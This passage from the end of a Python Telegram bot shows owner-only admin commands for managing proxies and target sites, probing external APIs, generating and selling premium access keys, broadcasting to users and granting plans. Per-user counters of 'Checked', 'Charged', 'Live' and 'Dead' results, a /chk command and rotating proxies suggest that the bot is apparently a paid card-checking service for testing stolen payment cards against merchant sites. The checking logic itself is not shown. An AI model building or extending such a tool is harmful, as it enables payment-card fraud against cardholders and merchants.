    total = await g_proxies()
    await update.message.reply_text(
        f"📊 *Proxy add result*\n\n"
        f"✅ live `{len(live)}` · ❌ dead `{len(dead)}` · ➖ bad `{bad}`\n"
        f"📥 added `{added}` · dup `{dup}`\n"
        f"🌐 global proxies: `{len(total)}`",
        parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_myproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    lst = await g_proxies()
    if not lst:
        return await update.message.reply_text("no global proxies")
    body = "\n".join(f"`{i+1}.` `{p}`" for i, p in enumerate(lst[:100]))
    more = f"\n… `{len(lst)-100}` more" if len(lst) > 100 else ""
    await update.message.reply_text(f"🌐 *Global proxies ({len(lst)}):*\n{body}{more}", parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_clearpxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await g_proxies_clear()
    await update.message.reply_text("🗑 global proxies cleared")


@_owner_only
async def cmd_health(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    msg = await update.message.reply_text(f"🔍 probing `{len(APIS)}` APIs…", parse_mode=ParseMode.MARKDOWN)
    live_apis, dead_apis = await probe_apis()
    proxies = await g_proxies()
    live_proxies, dead_proxies = await probe_proxies(proxies) if proxies else ([], [])
    lines = [
        f"🏥 *Health Check*",
        f"",
        f"⚙️ *APIs:* ✅ `{len(live_apis)}` · ❌ `{len(dead_apis)}`",
    ]
    if dead_apis:
        lines.append("\n*Dead APIs:*")
        for a in dead_apis[:10]:
            lines.append(f"• `{a}`")
        if len(dead_apis) > 10:
            lines.append(f"… +`{len(dead_apis)-10}` more")
    lines.append(f"\n🌐 *Proxies:* ✅ `{len(live_proxies)}` · ❌ `{len(dead_proxies)}`")
    try:
        await msg.edit_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)
    except Exception:
        await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    nsites = len(await g_sites())
    nproxies = len(await g_proxies())
    text = (
        f"👑 *Admin Panel*\n\n"
        f"🌐 sites: `{nsites}`\n"
        f"🌐 proxies: `{nproxies}`\n"
        f"⚙️ APIs: `{len(APIS)}`\n\n"
        f"Tap below 👇"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🌐 Sites", callback_data="adm_sites"),
         InlineKeyboardButton("🌐 Proxies", callback_data="adm_proxies")],
        [InlineKeyboardButton("🏥 Health", callback_data="adm_health"),
         InlineKeyboardButton("📊 Active Jobs", callback_data="adm_monitor")],
        [InlineKeyboardButton("🔑 Gen Keys", callback_data="adm_genkey_hint"),
         InlineKeyboardButton("📢 Broadcast", callback_data="adm_broadcast_hint")],
        [InlineKeyboardButton("👤 User Info", callback_data="adm_userinfo_hint"),
         InlineKeyboardButton("🎁 Give Plan", callback_data="adm_giveplan_hint")],
    ])
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)


@_owner_only
async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if len(ctx.args) < 4:
        return await update.message.reply_text(
            "usage: `/genkey premium <days> <qty> <max_dev>`", parse_mode=ParseMode.MARKDOWN)
    try:
        plan, days, qty, max_dev = ctx.args[0].lower(), int(ctx.args[1]), int(ctx.args[2]), int(ctx.args[3])
    except ValueError:
        return await update.message.reply_text("❌ bad numbers")
    if plan != "premium" or qty < 1 or qty > 50:
        return await update.message.reply_text("plan=premium, qty 1-50")
    keys = await db_key_create(plan, days, max_dev, qty, update.effective_user.id)
    key_lines = "\n".join(f"{i+1}. `{k}`" for i, k in enumerate(keys))
    text = (
        f"📢 OFFICIAL BROADCAST 📢\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"*🔑 MULTI-DEVICE KEYS GENERATED ✅*\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"👑 *Plan:* {plan.title()} Access\n"
        f"📅 *Duration:* {days} Days\n"
        f"👥 *Max Users Per Key:* {max_dev}\n"
        f"📊 *Quantity:* {qty}\n"
        f"━━━━━━━━━━━━━━━━━\n{key_lines}\n━━━━━━━━━━━━━━━━━\n"
        f"💡 *Redeem:* `/redeem KEY`\n"
        f"🤖 *Bot:* {BOT_USERNAME}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 Bot: {BOT_USERNAME}\n"
        f"👑 Admin: [Click here]({OWNER_LINK})\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, disable_web_page_preview=True)


@_owner_only
async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/broadcast <text>`", parse_mode=ParseMode.MARKDOWN)
    text = " ".join(ctx.args)
    uids = await db_all_user_ids()
    sent = failed = 0
    msg = await update.message.reply_text(f"📢 broadcasting to {len(uids)}…")
    for u in uids:
        try:
            await ctx.bot.send_message(u, text, parse_mode=ParseMode.MARKDOWN)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1
    await msg.edit_text(f"✅ `{sent}` · ❌ `{failed}`", parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_userinfo(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/userinfo <uid>`", parse_mode=ParseMode.MARKDOWN)
    try:
        uid = int(ctx.args[0])
    except ValueError:
        return await update.message.reply_text("bad uid")
    u = await db_user_get(uid)
    if not u:
        return await update.message.reply_text("not found")
    s = await db_stats_get(uid)
    exp_s = datetime.fromtimestamp(u.get("plan_expires") or 0, IST).strftime("%d %b %Y") if u.get("plan_expires") else "—"
    await update.message.reply_text(
        f"👤 *User* `{uid}`\n@{u.get('username','—')}\n"
        f"Plan {_plan_badge(u.get('plan','free'))} · Expires `{exp_s}`\n\n"
        f"Checked `{s['checked']}` · Charged `{s['charged']}` · Live `{s['live']}` · "
        f"Dead `{s['dead']}` · Err `{s['errors']}` · APIErr `{s['api_errors']}`",
        parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_giveplan(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if len(ctx.args) < 2:
        return await update.message.reply_text("usage: `/giveplan <uid> <days>`", parse_mode=ParseMode.MARKDOWN)
    try:
        uid, days = int(ctx.args[0]), int(ctx.args[1])
    except ValueError:
        return await update.message.reply_text("bad numbers")
    async with aiosqlite.connect(DB_PATH) as db:
        exp = int(time.time()) + days * 86400
        await db.execute(
            "INSERT INTO users (user_id, plan, plan_expires, first_seen, last_seen) VALUES (?,?,?,?,?) "
            "ON CONFLICT(user_id) DO UPDATE SET plan='premium', plan_expires=excluded.plan_expires",
            (uid, "premium", exp, int(time.time()), int(time.time())))
        await db.commit()
    await update.message.reply_text(f"✅ {uid} → premium {days}d")


@_owner_only
async def cmd_revoke(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/revoke KEY`", parse_mode=ParseMode.MARKDOWN)
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("UPDATE keys SET revoked=1 WHERE key=?", (ctx.args[0],))
        await db.commit()
    await update.message.reply_text("✅ revoked")


@_owner_only
async def cmd_monitor(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    active = [u for u, r in running.items() if r]
    if not active:
        return await update.message.reply_text("📊 no active jobs")
    body = "\n".join(f"• `{u}` — running" for u in active)
    await update.message.reply_text(f"📊 *Active ({len(active)}):*\n{body}", parse_mode=ParseMode.MARKDOWN)


# ─────────────── callbacks ───────────────
async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    d = q.data

    # public
    if d == "buy":
        return await q.message.reply_text(f"💎 Contact owner: {OWNER_LINK}", disable_web_page_preview=True)
    if d == "stats":
        s = await db_stats_get(q.from_user.id)
        return await q.message.reply_text(
            f"Checked `{s['checked']}` · Charged `{s['charged']}` · Live `{s['live']}` · Dead `{s['dead']}`",
            parse_mode=ParseMode.MARKDOWN)

    # admin-only below
    if not _is_owner(q.from_user.id):
        return

    if d == "adm_sites":
        lst = await g_sites()
        body = "\n".join(f"`{i+1}.` `{s}`" for i, s in enumerate(lst[:50])) or "—"
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("➕ Add", callback_data="adm_addsites_hint"),
            InlineKeyboardButton("🗑 Clear", callback_data="adm_clearsites"),
            InlineKeyboardButton("🔙", callback_data="adm_back"),
        ]])
        await q.message.reply_text(f"🌐 *Sites ({len(lst)}):*\n{body}", parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    elif d == "adm_addsites_hint":
        await q.message.reply_text("`/addsites domain.com` or reply .txt with /addsites", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_clearsites":
        await g_sites_clear()
        await q.message.reply_text("🗑 sites cleared")
    elif d == "adm_proxies":
        lst = await g_proxies()
        body = "\n".join(f"`{i+1}.` `{p}`" for i, p in enumerate(lst[:50])) or "—"
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("➕ Add", callback_data="adm_addpxy_hint"),
            InlineKeyboardButton("🗑 Clear", callback_data="adm_clearpxy"),
            InlineKeyboardButton("🔙", callback_data="adm_back"),
        ]])
        await q.message.reply_text(f"🌐 *Proxies ({len(lst)}):*\n{body}", parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    elif d == "adm_addpxy_hint":
        await q.message.reply_text("`/addpxy host:port` or reply .txt with /addpxy", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_clearpxy":
        await g_proxies_clear()
        await q.message.reply_text("🗑 proxies cleared")
    elif d == "adm_health":
        live_apis, dead_apis = await probe_apis()
        proxies = await g_proxies()
        live_proxies, dead_proxies = await probe_proxies(proxies) if proxies else ([], [])
        await q.message.reply_text(
            f"🏥 *Health*\n"
            f"⚙️ APIs: ✅ `{len(live_apis)}` · ❌ `{len(dead_apis)}`\n"
            f"🌐 Proxies: ✅ `{len(live_proxies)}` · ❌ `{len(dead_proxies)}`",
            parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_monitor":
        active = [u for u, r in running.items() if r]
        if not active:
            await q.message.reply_text("📊 no active jobs")
        else:
            body = "\n".join(f"• `{u}` — running" for u in active)
            await q.message.reply_text(f"📊 *Active ({len(active)}):*\n{body}", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_genkey_hint":
        await q.message.reply_text("`/genkey premium <days> <qty> <max_dev>`", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_broadcast_hint":
        await q.message.reply_text("`/broadcast <text>`", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_userinfo_hint":
        await q.message.reply_text("`/userinfo <uid>`", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_giveplan_hint":
        await q.message.reply_text("`/giveplan <uid> <days>`", parse_mode=ParseMode.MARKDOWN)
    elif d == "adm_back":
        await cmd_admin_from_cb(q)


async def cmd_admin_from_cb(q):
    nsites = len(await g_sites())
    nproxies = len(await g_proxies())
    text = (
        f"👑 *Admin Panel*\n\n"
        f"🌐 sites: `{nsites}`\n"
        f"🌐 proxies: `{nproxies}`\n"
        f"⚙️ APIs: `{len(APIS)}`\n\n"
        f"Tap below 👇"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🌐 Sites", callback_data="adm_sites"),
         InlineKeyboardButton("🌐 Proxies", callback_data="adm_proxies")],
        [InlineKeyboardButton("🏥 Health", callback_data="adm_health"),
         InlineKeyboardButton("📊 Active Jobs", callback_data="adm_monitor")],
        [InlineKeyboardButton("🔑 Gen Keys", callback_data="adm_genkey_hint"),
         InlineKeyboardButton("📢 Broadcast", callback_data="adm_broadcast_hint")],
        [InlineKeyboardButton("👤 User Info", callback_data="adm_userinfo_hint"),
         InlineKeyboardButton("🎁 Give Plan", callback_data="adm_giveplan_hint")],
    ])
    await q.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)


# ─────────────── boot ───────────────
async def _on_startup(app):
    await db_init()
    _client_get()
    print(f"{BOT_NAME} v5 up · {len(APIS)} APIs · x{BATCH_CONCURRENCY} parallel · paced")


async def _on_shutdown(app):
    global _client
    if _client and not _client.is_closed:
        await _client.aclose()


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN missing")
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(_on_startup)
        .post_shutdown(_on_shutdown)
        .build()
    )
    handlers = [
        ("start", cmd_start),
        ("chk", cmd_chk), ("stop", cmd_stop),
        ("stats", cmd_stats), ("redeem", cmd_redeem), ("buy", cmd_buy),
        ("admin", cmd_admin), ("monitor", cmd_monitor), ("health", cmd_health),
        ("addsites", cmd_addsites), ("mysites", cmd_mysites), ("clearsites", cmd_clearsites),
        ("addpxy", cmd_addpxy), ("myproxy", cmd_myproxy), ("clearpxy", cmd_clearpxy),
        ("genkey", cmd_genkey), ("broadcast", cmd_broadcast),
        ("userinfo", cmd_userinfo), ("giveplan", cmd_giveplan), ("revoke", cmd_revoke),
    ]
    for name, fn in handlers:
        app.add_handler(CommandHandler(name, fn))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()